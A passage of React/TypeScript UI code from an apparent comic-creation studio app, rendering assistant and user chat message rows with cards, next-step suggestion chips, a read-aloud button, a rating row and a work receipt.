  const settleFor = (card: Card): CardSettle | undefined => (settles && card && typeof card.id === 'string' ? settleOf(settles, msg, card) : undefined);
  // Q-SETTLE: a settled card that shows nothing takes no room at all — a gate's own breakdown (folded into the gate's
  // line), a question the chat moved past with nothing chosen, looks nobody picked.
  const replyWords = [text, folded.more].filter(Boolean).join('\n\n');
  const waiting = cards.some((c) => !!c && settleFor(c)?.state !== 'settled' && isBlockingCard(c, studio.doc));
  // A reply shows one thing at a time (shared/comic/replyShape.ts): a live card that only repeats these words, or a recap
  // or ideas card beside an open question or Approve, steps aside. It never hides a card that must be seen.
  const repeats = (card: Card): boolean => settleFor(card)?.state !== 'settled' && hidesOnScreen(card, { text: replyWords, waiting });
  const hidden = (card: Card): boolean => isHiddenSettle(card, settleFor(card)) || repeats(card);
  const shown = knownCards(msg).filter((c) => !hidden(c));
  // The latest reply always offers a next move: its own nextSteps, else old suggestions, else a free client-side step
  // ("See the pages" / "Read it") so the conversation never dead-ends — except under a card still waiting for an answer
  // (its own buttons are the next step), and never more than the voice's cap (shared/comic/chipPolicy.ts).
  const liveCards = shown.filter((c) => settleFor(c)?.state !== 'settled');
  // The voice's chip table first (no fillers; young and simple get "Pick a look", no sheets before a plan, and
  // Read it · Make another once every page is drawn), then the cap and the no-chips-under-a-question rule.
  // "Read to me" (fn-readaloud) only where this device has a voice for the comic's language.
  const canReadAloud = useHasVoice(studio.doc ? studio.doc.format?.language || 'en' : null);
  // Listen reads the reply itself, so the young and simple voices' Listen-first asks for a voice in the reply's own
  // language (ReadReplyAloud's replyReadingOf: the language Listen will speak), not the comic's.
  const replyReading = useMemo(() => (replyWords ? replyReadingOf(replyWords) : null), [replyWords]);
  const canListen = useHasVoice(replyReading?.lang ?? null, replyReading?.confident ?? true);
  // A picture drawn again asks one thing first: Keep it, or the other take. Decided (kept here or on the Change card, or
  // the earlier one brought back), the comic's own next steps come up. The Change card's own buttons ask it by themselves.
  const take = takeInQuestion(msg, studio.doc);
  const kept = useTakeKept(studio.doc?.id, take?.path);
  const wentBack = !!take?.earlier && !!studio.doc && currentPathOf(msg, studio.doc) === take.earlier;
  const decided = !!take && (kept || wentBack);
  const askedByCard = !!take && !decided && liveCards.some((c) => c.type === 'change');
  // With the pages on screen beside the chat, a chip that only opens them would do nothing.
  const allChips = chipsFor(msg, studio.doc, { fallback: true });
  const offered = allChips.filter((c) => !(studio.pagesInView && opensPages(c.step)));
  // Its next step is on those pages, so nothing left here is the main one.
  const nextInView = allChips.length > offered.length && allChips[0] !== offered[0];
  const chips = showSuggestions && !askedByCard
    ? chipPolicy(
        voiceChips(decided ? stepsOnceDecided(offered, (c) => c.step) : offered, sv.voice, studio.doc, (c) => c.step, (step) => ({ step })).filter((c) => canReadAloud || !isReadToMeStep(c.step)),
        { voice: sv.voice, cards: liveCards, doc: studio.doc, stepOf: (c) => c.step }
      )
        .filter((c) => !(liveCards.some((card) => card.type === 'translation') && onTranslationCard(c.step)))
        .filter((c) => !(liveCards.some((card) => card.type === 'breakdown') && onBookCard(c.step, studio.doc)))
    : [];
  // A reply that only asked something the chat has moved past, with no words of its own, leaves nothing behind.
  if (assistantRowEmpty(msg, { draft, streaming, settles, showSuggestions, doc: studio.doc })) return null;
  // Never silent: a committed reply with no words and nothing this client can show (no cards, or
  // only card types it doesn't know yet) still says something.
  const silent = !text && !streaming && shown.length === 0;
  const ratingRow = rating && !streaming && !!text ? <ReplyRating msg={msg} comicId={studio.doc?.id} always={!quiet} className={gone ? NOT_ON_TOUCH : undefined} voice={sv.voice} /> : null;
  // Listen (fn-readaloud; code-chat-director-no-listen): a finished reply with words is read aloud by this device's own
  // voice in the reply's language, its More included. Never while it streams (it would read half a reply); hidden where
  // the browser cannot speak, and a device with no voice for the reply's language says so (ReadReplyAloud). An older
  // reply keeps it quiet on a pointer that can hover, as its thumbs do, and has neither on touch.
  // The young and simple voices (KID-5): Listen comes first, right under the reply's words (many of them listen before
  // they read), and only where this device has a voice for the reply's language (no "install a voice" there). Every
  // reply keeps it, also on touch: without it an older answer is lost to someone who does not read yet.
  const calm = !!studio.doc && (sv.voice === 'young' || sv.voice === 'simple');
  const listenText = !streaming && draft === undefined && text && (!calm || canListen) ? replyWords : '';
  // A block of its own, never an inline box: alone in the reply's column an inline row sits in a line box that starts
  // right under the card above it (its gap is inside that line), and the line box takes the taps of a card's last
  // button where it reaches past the card (a finished drawing's Details and View the pages).
  const listenNode = listenText ? (
    <div
      className={cx('flex min-w-0 flex-wrap items-center gap-1 text-[12px] text-[var(--ds-muted)]', quiet && REPLY_QUIET, gone && !calm && NOT_ON_TOUCH)}
      {...(calm ? { 'data-listen-first': '' } : {})}
    >
      <ReadReplyAloud text={listenText} resetKey={msg.id} className={calm ? LISTEN_FIRST_BUTTON : LISTEN_BUTTON} />
    </div>
  ) : null;
  const listenFirst = calm ? listenNode : null;
  const listen = calm ? null : listenNode;
  // On the work receipt's line, Listen and the rating are its own items (the line gives an open rating note a full line
  // of its own); without a receipt they share a row of their own that does the same.
  const onReceiptLine = !streaming && receiptShows(msg.receipt) && !!studio.doc;
  const actionRow =
    listen && ratingRow ? (
      onReceiptLine ? (
        <>
          {listen}
          {ratingRow}
        </>
      ) : (
        <div className={cx('flex min-w-0 flex-wrap items-center gap-x-2 gap-y-1 [&>[data-reply-rating=noting]]:basis-full', gone && NOT_ON_TOUCH)}>
          {listen}
          {ratingRow}
        </div>
      )
    ) : (
      listen || ratingRow
    );
  return (
    <div ref={row} className="group/reply relative min-w-0" data-role="assistant" data-reply={msg.id}>
      <GutterMark />
      {/* Every block sits on the words' measure; a card of pictures may grow past it (measure.ts). Consecutive settled
          rows sit 4 px apart (a compact log); everything else keeps the reply's 12 px. */}
      <div className={cx('min-w-0 space-y-3 [&>*]:mx-auto [&>*]:w-full [&>*]:max-w-[46rem] [&>[data-picture-card]]:max-w-[64rem] [&>[data-settled-slot]+[data-settled-slot]]:!mt-1', fresh && 'ds-stagger')}>
        {(text || streaming) && (
          <div className="min-w-0 text-[14px] leading-relaxed text-[var(--ds-ink)] [overflow-wrap:anywhere]">
            {text ? <ChatMarkdown text={text} className="comicstudio-md" /> : null}
            {streaming && <StreamingCaret />}
          </div>
        )}
        {listenFirst}
        {folded.more && <ReplyMore id={`reply-more-${idScope}${msg.id}`} text={folded.more} phone={sv.surface === 'phone'} />}
        {silent && <p className="text-[13.5px] leading-relaxed text-[var(--ds-muted)]">Done. The board shows the latest.</p>}
        {cards.map((card) => {
          if (!card) return null;
          const settle = settleFor(card);
          if (hidden(card)) return null;
          const settled = settle?.state === 'settled';
          return (
            <div key={card.id} className="min-w-0" data-card-slot={card.id} {...(settled ? { 'data-settled-slot': '' } : isPictureCard(card.type) ? { 'data-picture-card': '' } : {})}>
              <CardRenderer card={card} studio={studio} message={msg} {...(settles ? { settle: settle ?? null } : {})} />
            </div>
          );
        })}
        {(chips.length > 0 || (showSuggestions && decided)) && (
          <NextStepChips
            chips={chips}
            studio={studio}
            quiet={nextInView || liveCards.some((c) => isBlockingCard(c, studio.doc))}
            {...(take && !decided && studio.doc ? { onKeep: () => keepTake(studio.doc!.id, take.path) } : {})}
            {...(decided ? { note: wentBack ? 'The earlier picture is back.' : 'Kept.' } : {})}
          />
        )}
        {/* The work receipt (work-receipts.md) sits under the reply, its More and its cards, sharing a row with the rating. */}
        {onReceiptLine && msg.receipt ? (
          <ReceiptRow msg={{ id: msg.id, receipt: msg.receipt }} studio={studio} voice={sv.voice} phone={sv.surface === 'phone'} aside={actionRow} />
        ) : (
          actionRow
        )}
      </div>
    </div>
  );
};

// ── Rows (what the pane renders) ─────────────────────────────────────────────

export interface UserMessageRowProps {
  msg: Msg;
  /** useRowStudio's controller (kept while only the drafts change). */
  studio: ComicStudioController;
  /** The doc id the entrance baseline is kept under (seedEntrances). */
  docKey?: string;
  /** The latest committed user message (Assign); undefined = today's behaviour. */
  latest?: boolean;
}

/** A committed user message as the pane renders it: memoised, rising in only when fresh. */
export const UserMessageRow = React.memo(function UserMessageRow({ msg, studio, docKey, latest }: UserMessageRowProps) {
  const fresh = useFreshEntrance(docKey, msg, 'committed');
  return <UserBubble text={msg.text} attachments={msg.attachments} urlFor={studio.urlFor} studio={studio} latest={latest} fresh={fresh} />;
});

/** This tab's message on its way (studio.pendingMessage): it rises in as the creator sends it. */
export const PendingMessageRow: React.FC<Omit<UserBubbleProps, 'fresh' | 'studio' | 'latest'> & { id: string; at: number; docKey?: string }> = ({ id, at, docKey, ...bubble }) => {
  const fresh = useFreshEntrance(docKey, { id, at, role: 'user', text: bubble.text }, 'pending');
  return <UserBubble {...bubble} fresh={fresh} />;
};

export interface AssistantMessageRowProps extends Omit<AssistantMessageProps, 'fresh'> {
  docKey?: string;
  /** A reply streaming before the server has committed it (its entrance plays as it starts). */
  uncommitted?: boolean;
}

/** A director reply as the pane renders it: memoised (a token delta re-renders only the reply it streams into). */
export const AssistantMessageRow = React.memo(function AssistantMessageRow({ docKey, uncommitted, ...props }: AssistantMessageRowProps) {
  const fresh = useFreshEntrance(docKey, props.msg, uncommitted ? 'draft' : 'committed');
  return <AssistantMessage {...props} fresh={fresh} />;
});
